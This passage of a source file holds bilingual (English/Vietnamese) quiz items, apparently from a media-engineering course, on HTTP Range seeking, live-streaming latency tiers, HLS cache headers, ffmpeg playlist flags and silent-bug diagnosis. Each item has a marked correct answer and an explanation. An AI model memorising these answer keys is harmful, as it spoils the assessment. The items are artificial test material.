            'Việc tua trong trình duyệt được cài đặt bằng một yêu cầu HTTP Range, và máy chủ phải giữ đúng phần của nó trong giao thức đó ở hai chỗ. Thứ nhất, nó phải quảng bá khả năng đó bằng <code>Accept-Ranges: bytes</code>, không thì client sẽ không thử. Thứ hai, khi một yêu cầu tới mang <code>Range: bytes=…</code>, phản hồi phải là <code>206</code> kèm một <code>Content-Range</code> nêu rõ lát cắt và kích thước tổng, và phần thân phải đúng là lát cắt đó. Mã trạng thái là phần hay bị bỏ qua, và nó chính là thứ gây ra cái triệu chứng gây bối rối: <code>200</code> nghĩa là "đây là toàn bộ biểu diễn", nên một trình duyệt nhận được phần thân dở dang dưới mã <code>200</code> sẽ kết luận rằng file ngắn như vậy hoặc file bị hỏng, và kiểu hỏng đó trông như file lỗi chứ không như một tính năng còn thiếu. Đây là một trong những thứ bạn được miễn phí từ kho object và mất ngay khi đặt một route file-riêng-tư ra phía trước nó. Phương án 1 là cần nhưng không đủ — việc phát progressive ở câu trước vốn đã có độ dài mà vẫn cần Range để tua được. Phương án 2 mô tả một bug có thật và ở ngay cạnh (Chương 3), nhưng nó gây KHỞI ĐỘNG chậm chứ không gây tua-thì-tải-lại, và tab network sẽ không hiện cái mã <code>200</code> tố cáo kia. Phương án 3 lẫn việc cache với việc truyền từng phần; một header immutable giúp cho những lần ghé lại và chẳng làm gì cho một lần tua trong cùng một lượt phát.',
          ),
        }),

        /* ── Chương 8 — media trực tiếp (3 câu) ───────────────────────────── */

        // q44 · đáp án 0
        mcq({
          prompt: B(
            'A product team says "we need live video". Which question decides the architecture, and what does each answer commit you to?',
            'Một nhóm sản phẩm nói "bọn mình cần video trực tiếp". Câu hỏi nào quyết định kiến trúc, và mỗi câu trả lời buộc bạn vào cái gì?',
          ),
          options: [
            B(
              'Do participants converse in real time? Sub-500 ms conversation requires WebRTC (P2P for 1-on-1, or a stateful SFU for multi-party calls that scales per participant without CDN caching). One-way viewing uses HLS: 15–45 s on CDN, or 2–6 s LL-HLS when chat would spoil it.',
              'Người tham gia có đối thoại trực tiếp không? Đối thoại dưới 500 ms cần WebRTC (P2P cho gọi 1-1, còn gọi nhóm cần SFU có trạng thái tăng chi phí theo số người và không qua CDN). Chỉ xem thì dùng HLS: 15–45 giây trên CDN, hoặc LL-HLS 2–6 giây khi có chat đồng bộ.',
            ),
            B(
              'How many concurrent viewers are expected? Below a few thousand viewers, WebRTC is simpler to operate because it avoids segmenting, manifests, and CDN caching rules; only large broadcasts need HLS, so audience size alone picks the architecture.',
              'Dự kiến có bao nhiêu người xem đồng thời? Dưới vài nghìn người thì WebRTC vận hành gọn hơn vì không cần cắt segment, tạo manifest hay cấu hình CDN; chỉ phát sóng quy mô rất lớn mới cần HLS, nên số người xem là biến duy nhất chọn kiến trúc.',
            ),
            B(
              'What video resolution is required? WebRTC congestion control caps streams at 720p to protect real-time latency, so any 1080p or 4K broadcast must run over HLS regardless of interactivity, meaning latency tiers follow directly from resolution.',
              'Cần phát ở độ phân giải nào? Cơ chế chống tắc nghẽn của WebRTC giới hạn luồng tối đa 720p để giữ độ trễ thấp, nên mọi luồng 1080p hay 4K đều buộc dùng HLS bất kể có tương tác hay không, tức bậc độ trễ suy trực tiếp từ độ phân giải.',
            ),
            B(
              'Must the live stream be recorded for VOD replay? If yes, you must write segments anyway so HLS comes essentially free; if no, WebRTC avoids touching disk at all — making recording requirements the real dividing line between the two stacks.',
              'Luồng trực tiếp có cần lưu lại để xem VOD không? Nếu có thì đằng nào cũng phải cắt segment nên dùng HLS coi như miễn phí; nếu không thì WebRTC tránh hẳn việc ghi đĩa — khiến yêu cầu ghi hình mới là ranh giới thật giữa hai kiến trúc.',
            ),
          ],
          correct: 0,
          explanation: EX(
            '"Live" names three very different systems, and picking a technology before picking a latency tier is how teams end up rewriting. Tier 1 is 15–45 seconds: standard HLS segments on a CDN, no media server, flat scaling cost. Tier 2 is 2–6 seconds: low-latency HLS with partial segments, still CDN-friendly. Tier 3 is 100–500 ms: WebRTC — peer-to-peer (with STUN/TURN) for 1-on-1 calls, or a stateful selective forwarding unit (SFU) for multi-party rooms whose cost scales with participants and cannot be cached on a CDN. Moving from tier 1 to 2 requires origin/packaging changes; moving from tier 2 to 3 is a full rewrite. The deciding question is whether people converse, because two-way conversation is what truly requires sub-500 ms latency; passive viewing belongs on HLS. A synchronous side channel like chat or live bidding alongside a 25-second stream spoils the video, which is what pushes watching from tier 1 to tier 2. Option 2 gets scaling backwards — WebRTC struggles with large audiences. Option 3 invents a 720p WebRTC cap. Option 4 picks an orthogonal requirement: any tier can be recorded.',
            'Chữ "trực tiếp" chỉ ba hệ thống khác hẳn nhau, và chọn công nghệ trước khi chốt bậc độ trễ là cách nhanh nhất dẫn tới phải viết lại. Bậc 1 là 15–45 giây: segment HLS thường trên CDN, không cần máy chủ media, mở rộng khán giả với chi phí phẳng. Bậc 2 là 2–6 giây: HLS độ trễ thấp dùng partial segment, vẫn đi qua CDN. Bậc 3 là 100–500 ms: WebRTC — chạy P2P (kèm STUN/TURN) cho gọi 1-1, hoặc qua máy chủ SFU có trạng thái cho phòng nhiều người với chi phí tăng theo số người tham gia và không cache CDN được. Lên từ bậc 1 sang 2 phải đổi origin và đóng gói; lên bậc 3 là viết lại toàn bộ. Câu hỏi chốt kiến trúc là người tham gia có đối thoại không, vì chỉ đối thoại mới cần độ trễ dưới 500 ms; còn xem một chiều thì dùng HLS rẻ hơn rất nhiều. Nếu có kênh phụ đồng bộ như chat hay đấu giá cạnh luồng trễ 25 giây thì khán giả bị lộ kết quả trước, buộc phải chuyển từ bậc 1 sang bậc 2. Phương án 2 nói ngược về khả năng mở rộng — WebRTC mới là bên vất vả với lượng khán giả lớn. Phương án 3 bịa ra giới hạn 720p. Phương án 4 nêu yêu cầu độc lập: bậc nào cũng ghi lại thành VOD được.',
          ),
        }),

        // q45 · đáp án 3
        mcq({
          prompt: B(
            'A live HLS stream plays for about twelve seconds for every viewer and then stops. The origin reports no errors, CPU is normal, and the encoder is still writing segments to disk. What is the most likely cause?',
            'Một luồng HLS trực tiếp phát được khoảng mười hai giây với mọi người xem rồi dừng. Origin không báo lỗi nào, CPU bình thường, và bộ encode vẫn đang ghi segment xuống đĩa. Nguyên nhân khả dĩ nhất là gì?',
          ),
          options: [
            B(
              'The encoder lost its ingest feed and is writing empty zero-byte segments; origin reports no errors because empty files write cleanly, and every viewer stops right after the twelve seconds of media recorded before the drop.',
              'Bộ encode mất luồng đầu vào và đang ghi các segment 0 byte; origin không báo lỗi vì ghi file rỗng vẫn thành công, còn mọi người xem dừng đúng sau mười hai giây nội dung kịp thu được trước khi tín hiệu đứt.',
            ),
            B(
              '<code>-hls_list_size</code> is configured too small so segments roll off the playlist faster than players download them; twelve seconds equals six two-second segments — one playlist window — pointing directly to that flag over caching.',
              '<code>-hls_list_size</code> đặt quá nhỏ khiến segment trượt khỏi playlist nhanh hơn tốc độ tải của trình phát; mười hai giây đúng bằng sáu segment hai giây — một cửa sổ playlist — nên dấu hiệu này chỉ thẳng vào cờ đó chứ không phải cache.',
            ),
            B(
              '<code>delete_segments</code> is pruning <code>.ts</code> files while players are still fetching them, causing requests for older entries to fail and halting playback at the oldest remaining file on disk with a synchronized wave of 404 errors.',
              '<code>delete_segments</code> đang xoá các file <code>.ts</code> trong lúc người xem vẫn đang tải, làm các yêu cầu tới segment cũ thất bại và khiến việc phát dừng ở file cũ nhất còn trên đĩa kèm một đợt lỗi 404 đồng loạt.',
            ),
            B(
              'The manifest kept VOD cache headers (<code>max-age=31536000, immutable</code>), pinning the initial playlist on CDN so origin looks idle. Use a ~1-segment <code>max-age</code> and verify by curling twice 10 s apart.',
              'Manifest dùng nhầm cache VOD (<code>max-age=31536000, immutable</code>), ghim cứng playlist đầu trên CDN nên origin trông nhàn rỗi. Đặt <code>max-age</code> cỡ một segment rồi kiểm bằng cách curl hai lần cách nhau 10 giây.',
            ),
          ],
          correct: 3,
          explanation: EX(
            'Segments and manifests have opposite caching requirements, and copying the VOD configuration is how they get confused. A segment is immutable — <code>seg-00042.ts</code> never changes once written — so a year-long <code>immutable</code> cache is exactly right. A live manifest is the opposite: it gains an entry every couple of seconds and drops one off the front, so it is the most volatile object in the system. Pin it and the CDN serves the version captured at stream start to every viewer forever; they play the segments it lists, run out, and stop. The detail that makes this hard to diagnose is stated in the answer: the origin has never looked healthier, because a pinned manifest means the CDN stops asking it anything, so request rates fall and error rates stay at zero. The check is deliberately crude and takes ten seconds — fetch the manifest twice with a gap and diff them; a live playlist that has not changed is a broken one. The three distractors are all real live-streaming failures and each produces a different signature: a dead input shows up as segments of a few hundred bytes, an undersized window produces stalls and jumps rather than a clean stop at the same point for everyone, and premature deletion produces 404s in the access log. The defining feature of the cache case is that it leaves no trace anywhere on the server.',
            'Segment và manifest có yêu cầu cache NGƯỢC NHAU, và chép cấu hình VOD sang là cách người ta lẫn hai thứ. Một segment là bất biến — <code>seg-00042.ts</code> không bao giờ đổi một khi đã ghi — nên một cache <code>immutable</code> dài một năm là hoàn toàn đúng. Một manifest trực tiếp thì ngược lại: nó thêm một mục sau mỗi vài giây và bỏ một mục ở đầu, nên nó là object hay thay đổi nhất trong cả hệ thống. Ghim nó lại thì CDN phục vụ cho mọi người xem cái bản chụp lúc luồng bắt đầu, mãi mãi; họ phát hết những segment nó liệt kê, hết bài, rồi dừng. Chi tiết làm việc chẩn đoán khó nằm ngay trong câu trả lời: origin chưa bao giờ trông khoẻ hơn, vì một manifest bị ghim nghĩa là CDN thôi hỏi nó bất cứ thứ gì, nên tốc độ request giảm và tỉ lệ lỗi đứng ở không. Phép kiểm cố ý thô sơ và tốn mười giây — lấy manifest hai lần cách quãng rồi diff; một playlist trực tiếp mà không đổi là một playlist hỏng. Ba phương án nhiễu đều là những kiểu hỏng có thật của phát trực tiếp và mỗi cái để lại một chữ ký khác nhau: đầu vào chết thì hiện ra thành các segment chỉ vài trăm byte, một cửa sổ quá nhỏ thì gây khựng và nhảy chứ không dừng gọn ở cùng một chỗ với mọi người, còn xoá sớm thì để lại các mã 404 trong log truy cập. Đặc điểm định danh của trường hợp cache là nó không để lại dấu vết nào trên máy chủ cả.',
          ),
        }),

        // q46 · đáp án 0
        mcq({
          prompt: B(
            'A VOD encode was adapted for live and the resulting playlist inspected:' +
              code("#EXT-X-VERSION:6\n#EXT-X-TARGETDURATION:2\n#EXT-X-MEDIA-SEQUENCE:2\n#EXT-X-INDEPENDENT-SEGMENTS\n#EXTINF:2.000000,\nseg-00002.ts\n#EXTINF:2.000000,\nseg-00003.ts\n#EXTINF:2.000000,\nseg-00004.ts\n\nfile .ts còn lại trên đĩa: seg-00001 seg-00002 seg-00003 seg-00004") +
              'The command added <code>-hls_list_size 3</code> and <code>-hls_flags delete_segments</code>. What are those two doing?',
            'Một lượt encode VOD được chỉnh cho live và playlist thu được đem soi:' +
              code("#EXT-X-VERSION:6\n#EXT-X-TARGETDURATION:2\n#EXT-X-MEDIA-SEQUENCE:2\n#EXT-X-INDEPENDENT-SEGMENTS\n#EXTINF:2.000000,\nseg-00002.ts\n#EXTINF:2.000000,\nseg-00003.ts\n#EXTINF:2.000000,\nseg-00004.ts\n\nfile .ts còn lại trên đĩa: seg-00001 seg-00002 seg-00003 seg-00004") +
              'Câu lệnh đã thêm <code>-hls_list_size 3</code> và <code>-hls_flags delete_segments</code>. Hai cái đó đang làm gì?',
          ),
          options: [
            B(
              '<code>-hls_list_size 3</code> turns the playlist into a 3-entry sliding window with <code>#EXT-X-MEDIA-SEQUENCE:2</code> tracking the first index across refreshes, while <code>delete_segments</code> prunes old files after a short margin (keeping <code>seg-00001</code>) so lagging viewers avoid 404s.',
              '<code>-hls_list_size 3</code> biến playlist thành cửa sổ trượt 3 mục kèm <code>#EXT-X-MEDIA-SEQUENCE:2</code> đánh dấu chỉ số mục đầu qua các lần tải lại, còn <code>delete_segments</code> xoá file cũ sau một khoảng đệm (giữ <code>seg-00001</code>) để người xem trễ nhịp không dính 404.',
            ),
            B(
              '<code>-hls_list_size 3</code> caps how many segments ffmpeg buffers in RAM before flushing to disk, and <code>delete_segments</code> cleans up intermediate muxing scratch files; neither changes the playlist entries, which are governed solely by <code>-hls_time</code>.',
              '<code>-hls_list_size 3</code> giới hạn số segment ffmpeg giữ trong RAM trước khi xả xuống đĩa, còn <code>delete_segments</code> dọn các file nháp trung gian khi mux; không cờ nào thay đổi danh sách playlist vốn chỉ do <code>-hls_time</code> quyết định.',
            ),
            B(
              '<code>-hls_list_size 3</code> instructs players to hold a fixed three-segment playback buffer, while <code>delete_segments</code> removes finished chunks once the buffer advances; <code>#EXT-X-MEDIA-SEQUENCE</code> counts how many files have been deleted so far.',
              '<code>-hls_list_size 3</code> báo trình phát giữ cố định bộ đệm phát ba segment, còn <code>delete_segments</code> xoá các mẩu đã qua khi bộ đệm tiến lên; <code>#EXT-X-MEDIA-SEQUENCE</code> là bộ đếm số file đã bị xoá tính tới thời điểm hiện tại.',
            ),
            B(
              'Together they enable live DVR: list size defines the maximum rewind window for viewers and <code>delete_segments</code> trims disk storage to match. Without those two flags, live streams cannot be seeked at all, which separates live playlists from VOD.',
              'Cả hai phối hợp tạo tính năng DVR trực tiếp: kích thước danh sách quy định khoảng thời gian tua ngược tối đa và <code>delete_segments</code> cắt bớt đĩa cho khớp. Thiếu hai cờ này luồng live sẽ không tua được, đó là điểm phân biệt live với VOD.',
            ),
          ],
          correct: 0,
          explanation: EX(
            'A VOD playlist is a complete list that never changes once the encode finishes. A live playlist is a window that moves: entries appear at the end and disappear from the front, and <code>#EXT-X-MEDIA-SEQUENCE</code> is what stops a player losing its place — it names the index of the first entry, so a client that refreshes and sees the list start at 2 knows exactly which segments it has already played. Here the window is three, so seg-00000 and seg-00001 have scrolled off, and the sequence number moved to 2. On disk, <code>delete_segments</code> is the housekeeping half; without it, a stream running for a day at two-second segments leaves 43,200 files in the directory. Note the margin in the measurement: seg-00001 is gone from the playlist but still on disk, because a viewer a few seconds behind the live edge is still requesting it, and deleting exactly in step with the playlist would 404 them. One caution worth carrying from this measurement: on ffmpeg 8.1.2 this playlist still ends with <code>#EXT-X-ENDLIST</code>, because the input was a finite file that ended — a genuinely open-ended live source does not produce that tag. Do not use the presence of ENDLIST as your test for "is this configured for live"; the tags that distinguish them are <code>#EXT-X-PLAYLIST-TYPE</code> and a moving <code>#EXT-X-MEDIA-SEQUENCE</code>. Options 2 and 3 invent meanings for both flags. Option 4 describes DVR, which is a related feature built on the same window but is not what these two flags are for.',
            'Một playlist VOD là một danh sách đầy đủ không bao giờ đổi một khi lượt encode xong. Một playlist live là một cửa sổ di chuyển: các mục hiện ra ở cuối rồi biến mất ở đầu, và <code>#EXT-X-MEDIA-SEQUENCE</code> là thứ ngăn trình phát lạc chỗ — nó nêu chỉ số của mục ĐẦU TIÊN, nên một client làm mới rồi thấy danh sách bắt đầu từ 2 sẽ biết chính xác nó đã phát những segment nào. Ở đây cửa sổ là ba, nên seg-00000 và seg-00001 đã trượt khỏi, và số thứ tự dời sang 2. Trên đĩa, <code>delete_segments</code> là nửa dọn dẹp; không có nó thì một luồng chạy một ngày với segment hai giây để lại 43.200 file trong thư mục. Hãy để ý cái biên trong phép đo: seg-00001 đã rời khỏi playlist nhưng vẫn còn trên đĩa, vì một người xem tụt sau mép trực tiếp vài giây vẫn đang hỏi nó, và xoá đúng nhịp với playlist sẽ trả 404 cho họ. Một lưu ý đáng mang theo từ phép đo này: trên ffmpeg 8.1.2, playlist này VẪN kết thúc bằng <code>#EXT-X-ENDLIST</code>, vì đầu vào là một file hữu hạn đã kết thúc — một nguồn trực tiếp thật sự không có điểm dừng thì không sinh ra thẻ đó. Đừng dùng sự có mặt của ENDLIST làm phép kiểm cho câu "cái này đã cấu hình cho live chưa"; những thẻ phân biệt chúng là <code>#EXT-X-PLAYLIST-TYPE</code> và một <code>#EXT-X-MEDIA-SEQUENCE</code> đang di chuyển. Phương án 2 và 3 bịa ra ý nghĩa cho cả hai cờ. Phương án 4 mô tả DVR, một tính năng liên quan dựng trên cùng cái cửa sổ đó nhưng không phải công dụng của hai cờ này.',
          ),
        }),

        /* ── Chương 9 — chẩn đoán (2 câu) ─────────────────────────────────── */

        // q47 · đáp án 2
        mcq({
          prompt: B(
            'A user writes: "the video is black on my iPhone but fine on my laptop". You have the file. What is the first thing you do, and why that first?',
            'Một người dùng viết: "video đen trên iPhone của tôi nhưng tốt trên laptop". Bạn đang có cái file. Việc đầu tiên bạn làm là gì, và vì sao lại là việc đó trước?',
          ),
          options: [
            B(
              'Reproduce it in desktop DevTools switched to an iPhone device profile, because the report describes a rendering difference between devices and the mobile emulator exercises the iOS decode path closely enough to isolate it.',
              'Tái hiện lỗi trong DevTools máy tính ở chế độ giả lập iPhone, vì báo cáo mô tả khác biệt hiển thị giữa hai thiết bị và trình giả lập di động mô phỏng đường giải mã của iOS đủ sát để cô lập nguyên nhân.',
            ),
            B(
              'Inspect the CDN response headers with <code>curl -I</code>, because a black screen with intact audio is the textbook signature of a truncated HTTP transfer that keeps the audio track playable while dropping video frames.',
              'Kiểm tra header phản hồi từ CDN bằng <code>curl -I</code>, vì màn hình đen kèm âm thanh vẫn phát là chữ ký kinh điển của một lượt truyền HTTP bị cắt cụt giữ lại được track tiếng nhưng làm mất khung hình.',
            ),
            B(
              'Run <code>ffprobe</code> on the file first to check <code>pix_fmt</code>, codec, tag, and profile before reading app code: seeing <code>yuv422p</code>, <code>yuv444p</code>, 10-bit, or an iOS-incompatible tag/profile isolates an encode issue in a second.',
              'Chạy <code>ffprobe</code> lên file trước để xem <code>pix_fmt</code>, codec, tag và profile trước khi đọc mã app: thấy <code>yuv422p</code>, <code>yuv444p</code>, 10-bit hay tag/profile không hợp iOS sẽ cô lập ngay lỗi encode.',
            ),
            B(
              'Re-encode the video at a higher CRF and ask the user to retry, because a black frame on one phone almost always means the hardware decoder gave up on a temporary bitrate spike and removing the spike is the fastest test.',
              'Encode lại video với CRF cao hơn rồi nhờ người dùng thử lại, vì khung hình đen trên riêng một điện thoại gần như luôn do bộ giải mã phần cứng bỏ cuộc trước đỉnh bitrate và hạ đỉnh đó là cách thử nhanh nhất.',
            ),
          ],
          correct: 2,
          explanation: EX(
            'The ordering rule is the point, more than the specific answer. Media symptoms present far from their cause — a sideways photo is a missing rotate three modules away, a silent GIF is a constructor option, a frozen stream is a cache header — so the first move is always to reduce the number of systems in play. Downloading the object and probing it separates the file from the headers, the CDN and the renderer, and costs about a second. Inspecting <code>pix_fmt</code> (catching <code>yuv422p</code>, <code>yuv444p</code>, or 10-bit <code>yuv420p10le</code> where <code>-pix_fmt yuv420p</code> was missed) alongside <code>codec_name</code>, <code>codec_tag_string</code> (for example HEVC tagged <code>hev1</code> instead of <code>hvc1</code>), and <code>profile</code>/<code>level</code> tells you right away whether the file violates Apple hardware decoder expectations — note that <code>yuv420p</code> alone does not rule out an encode/packaging issue if the codec tag or profile/level is unsupported on iOS. Option 1 conflates four systems at once and adds a fifth, since a desktop browser\'s device emulation uses the desktop\'s decoders and cannot reproduce an Apple hardware decode path. Option 2 is a good second step and the right first step for a different symptom class (wrong content type, frozen manifest, seek re-downloading), but headers do not explain a decode failure. Option 4 changes two things at once, involves the user in a guess, and would not distinguish a fix from a coincidence.',
            'Quy tắc THỨ TỰ mới là điểm mấu chốt, hơn cả đáp án cụ thể. Triệu chứng media hiện ra ở rất xa nguyên nhân của nó — một tấm ảnh nằm nghiêng là một lời gọi rotate thiếu ở cách đó ba module, một GIF câm là một tuỳ chọn ở constructor, một luồng đóng băng là một header cache — nên nước đi đầu tiên luôn là giảm SỐ LƯỢNG HỆ THỐNG đang tham gia. Tải object về rồi probe nó là tách cái file ra khỏi các header, khỏi CDN và khỏi bộ dựng hình, và tốn khoảng một giây. Soi <code>pix_fmt</code> (bắt các trường hợp <code>yuv422p</code>, <code>yuv444p</code> hay 10-bit <code>yuv420p10le</code> do thiếu <code>-pix_fmt yuv420p</code>) cùng với <code>codec_name</code>, <code>codec_tag_string</code> (chẳng hạn HEVC gắn tag <code>hev1</code> thay vì <code>hvc1</code>) và <code>profile</code>/<code>level</code> cho biết ngay liệu file có vượt giới hạn bộ giải mã phần cứng của Apple không — lưu ý rằng riêng <code>yuv420p</code> vẫn chưa loại trừ hoàn toàn lỗi encode/đóng gói nếu tag hoặc profile/level không được iOS hỗ trợ. Phương án 1 gộp bốn hệ thống lại một lúc rồi thêm cái thứ năm, vì phần giả lập thiết bị của một trình duyệt desktop dùng bộ giải mã của chính desktop và không tái hiện được đường giải mã phần cứng của Apple. Phương án 2 là bước thứ hai tốt và là bước đầu tiên đúng cho một LỚP triệu chứng khác (sai loại nội dung, manifest đóng băng, tua thì tải lại), nhưng header không giải thích được một lỗi giải mã. Phương án 4 đổi hai thứ cùng lúc, lôi người dùng vào một phỏng đoán, và sẽ không phân biệt được một cách vá với một sự trùng hợp.',
          ),
        }),

        // q48 · đáp án 1
        mcq({
          prompt: B(
            'A common class of silent media bugs — such as an audio normalizer that skips loudness adjustment or a broken upload transform — returns HTTP 200, writes a structurally valid file, and logs at most one <code>warn</code>. What three ingredients does that failure class need, and which is the practical one to remove?',
            'Một lớp bug media câm phổ biến — chẳng hạn bộ chuẩn hoá âm thanh bỏ sót chỉnh độ to hoặc bước biến đổi upload hỏng âm thầm — vẫn trả HTTP 200, ghi ra một file hợp lệ về cấu trúc, và ghi nhiều nhất một dòng <code>warn</code>. Lớp hỏng đó cần ba nguyên liệu nào, và cái nào là cái thực dụng để loại bỏ?',
          ),
          options: [
            B(
              'Malformed input, missing input validation, and absent logging. Remove the logging gap: logging every media operation\'s input and output metadata exposes silent failures immediately as an abnormal input-to-output ratio on dashboards.',
              'Đầu vào lỗi, thiếu kiểm tra đầu vào và không có log. Hãy xoá khoảng trống log: ghi log siêu dữ liệu vào và ra cho mọi thao tác media sẽ phơi bày ngay các lỗi câm thành tỉ lệ vào-ra bất thường trên dashboard.',
            ),
            B(
              'A structurally valid output, nothing comparing output against intent, and a fallback or swallowed error masking failure. Remove the second: assert a property that only success produces (measured LUFS, orientation, page count) on the output artifact.',
              'Output hợp lệ về cấu trúc, không gì đối chiếu output với ý định ban đầu, và một đường dự phòng hay lỗi bị nuốt che lấp thất bại. Hãy bỏ cái thứ hai: khẳng định một thuộc tính chỉ thành công mới có (LUFS đo được, hướng xoay, số trang) ngay trên file đầu ra.',
            ),
            B(
              'A race condition, an automatic retry, and a CDN cache. Remove the retry, because retries turn a single transient failure into a repeatable wrong output that the cache then locks in and serves until users notice.',
              'Một race condition, cơ chế retry tự động và lớp cache CDN. Hãy bỏ retry, vì lượt thử lại biến một lỗi thoáng qua đơn lẻ thành kết quả sai ổn định rồi bị lớp cache ghim lại và phục vụ mãi cho tới khi người dùng báo.',
            ),
            B(
              'Weak types, missing unit tests, and stale documentation. Remove the type gap first, because modeling pipeline results as a discriminated union makes the "structurally valid yet semantically wrong" state unrepresentable at compile time.',
              'Thiếu kiểu chặt, thiếu unit test và tài liệu lỗi thời. Hãy xử lý khoảng trống kiểu trước, vì mô hình hoá kết quả pipeline bằng discriminated union sẽ khiến trạng thái "hợp lệ cấu trúc nhưng sai ngữ nghĩa" không biểu diễn được lúc biên dịch.',
            ),
          ],
          correct: 1,
          explanation: EX(
            'Score the two bugs against the recipe and it fits both exactly. The loudness bug: valid output (a correct 192 kbps MP3 that plays everywhere), nothing comparing it to intent (nothing measured the output\'s loudness), and a fallback (the <code>catch</code> re-encoded without normalisation and returned success). The injection: valid output (the thumbnail was produced correctly — ffmpeg ran, and so did the injected command), nothing asserting that <em>only</em> ffmpeg ran, and a fallback (<code>catch { return null }</code> made even total failure non-fatal by design). Removing any one ingredient surfaces the bug, but the other two usually deserve to stay: output is supposed to be valid, and a non-fatal thumbnail failure is a deliberate and correct choice. So the lever is the missing comparison. Pick a property that is <em>false</em> when the bug is present and measure it on the artifact you produced — re-measure the encoded audio and expect ≈ -14 LUFS, assert the rotated image is taller than it is wide, assert the animated output has 48 pages, watch the compression ratio in aggregate. Pair that with counting every fallback, because a path expected to be rare that fires on 100% of requests is the loudest signal available — but only if something is counting. Option 1 names a plausible trio, but neither bug involved bad input or absent logging; both logged, and nobody read it. Options 3 and 4 describe unrelated failure classes.',
            'Chấm hai cái bug theo công thức này thì nó khớp cả hai một cách chính xác. Bug độ to: output hợp lệ (một file MP3 192 kbps đúng chuẩn, phát được mọi nơi), không gì so nó với ý định (không gì đo độ to của output), và một đường dự phòng (khối <code>catch</code> encode lại không chuẩn hoá rồi trả về thành công). Vụ injection: output hợp lệ (thumbnail được sinh ra đúng — ffmpeg đã chạy, và cái lệnh được chèn cũng đã chạy), không gì khẳng định rằng CHỈ ffmpeg đã chạy, và một đường dự phòng (<code>catch { return null }</code> làm cho cả một lần hỏng hoàn toàn cũng không gây tử vong, theo đúng thiết kế). Bỏ đi một nguyên liệu bất kỳ là bug lộ ra, nhưng hai cái kia thường xứng đáng được ở lại: output đáng lẽ phải hợp lệ, và một lần hỏng thumbnail không gây tử vong là lựa chọn cố ý và đúng đắn. Nên cái cần gạt là PHÉP SO SÁNH CÒN THIẾU. Hãy chọn một thuộc tính SAI khi bug có mặt rồi đo nó trên chính hiện vật bạn sinh ra — đo lại âm thanh đã encode và kỳ vọng ≈ -14 LUFS, khẳng định tấm ảnh đã xoay cao hơn chiều rộng của nó, khẳng định output động có 48 trang, theo dõi tỉ lệ nén trên tổng thể. Hãy đi kèm việc ĐẾM mọi đường dự phòng, vì một đường được kỳ vọng là hiếm mà phát tác trên 100% số request là tín hiệu to nhất có thể có — nhưng chỉ khi có thứ gì đó đang đếm. Phương án 1 nêu một bộ ba nghe hợp lý, nhưng không bug nào trong hai liên quan tới đầu vào xấu hay thiếu log; cả hai đều có ghi log, chỉ là không ai đọc. Phương án 3 và 4 mô tả những lớp hỏng không liên quan.',
          ),
        }),

        /* ── Chương 10 — tổng kết (2 câu) ─────────────────────────────────── */

        // q49 · đáp án 1
        mcq({
          prompt: B(
            'You inherit a media pipeline that auto-rotates photos, converts animated GIFs to WebP, and normalizes audio loudness, with no regression tests. Security gates already have unit tests, so you can add three assertions specifically to catch <em>silent output bugs</em> before deploy. Which three, and why?',
            'Bạn tiếp quản một đường ống media có tự xoay ảnh, chuyển GIF động sang WebP và chuẩn hoá độ to âm thanh, nhưng chưa có bài test hồi quy nào. Các chốt bảo mật đã có unit test riêng, nên bạn được thêm đúng ba phép khẳng định chuyên bắt <em>bug output câm</em> trước khi deploy. Chọn ba cái nào, và vì sao?',
          ),
          options: [
            B(
              'Assert that <code>optimizeImage</code> does not throw on a valid JPEG, that <code>ffprobe</code> exits zero on the transcoded file, and that the upload route returns HTTP 200 — three fast smoke checks covering every subsystem on every commit.',
              'Khẳng định <code>optimizeImage</code> không ném lỗi với JPEG hợp lệ, <code>ffprobe</code> thoát mã 0 trên file đã transcode và route upload trả HTTP 200 — ba bài smoke test chạy nhanh bao phủ đủ cả ba hệ thống con trên mọi commit.',
            ),
            B(
              'Assert that an EXIF orientation 6 portrait comes out taller than wide, an animated GIF keeps its page count, and re-measuring quiet audio hits target LUFS — each checks an artifact property that flips false whenever the silent bug ships.',
              'Khẳng định ảnh dọc EXIF orientation 6 xuất ra cao hơn rộng, GIF động giữ nguyên số trang và đo lại file âm thanh nhỏ tiếng đạt mức LUFS mục tiêu — mỗi cái kiểm một thuộc tính hiện vật sẽ sai ngay khi bug câm xuất hiện.',
            ),
            B(
              'Re-assert that the pixel budget rejects a 16000×16000 PNG, the SVG gate rejects <code>image/svg+xml</code>, and a semicolon filename executes no command — duplicating input-rejection checks directly on the deploy pipeline is safer than inspecting outputs.',
              'Kiểm lại rằng ngân sách pixel chặn PNG 16000×16000, cổng SVG chặn <code>image/svg+xml</code> và tên file chứa dấu chấm phẩy không chạy lệnh — lặp lại các kiểm tra chặn đầu vào ngay trên pipeline deploy an toàn hơn việc soi output.',
            ),
            B(
              'Commit byte-for-byte snapshot assertions on all three encoded output buffers against golden fixtures — the strictest possible check, because any change to encoder flags, input handling, or library builds immediately surfaces as a binary diff.',
              'Commit ba bài test snapshot so từng byte trên ba buffer output đã encode với file vàng mẫu — phép kiểm chặt nhất có thể, vì mọi thay đổi ở cờ encoder, cách xử lý đầu vào hay bản dựng thư viện đều hiện ngay thành một diff nhị phân.',
            ),
          ],
          correct: 1,
          explanation: EX(
            'A useful test for silent output bugs must fail when the bug is present. All three failure modes here return normally and write structurally valid files, so option 1 ("did not throw", "exit 0", "HTTP 200") passes even while every bug is live. The three assertions in option 2 verify observable properties of the <em>output artifact</em> that flip when a step breaks: an orientation 6 portrait stays landscape if <code>.rotate()</code> is missing; an animated GIF collapses to one page if <code>{ animated: true }</code> is omitted from the constructor; and re-measuring a quiet audio track reads the original loudness instead of target LUFS if pass 2 fails to apply measured values. Option 3 re-tests input-rejection security gates that the prompt notes are already unit-tested and does nothing to catch silent output regressions. Option 4 is the golden-file trap: byte-for-byte snapshots break on routine encoder upgrades unrelated to your code and end up regenerated blindly.',
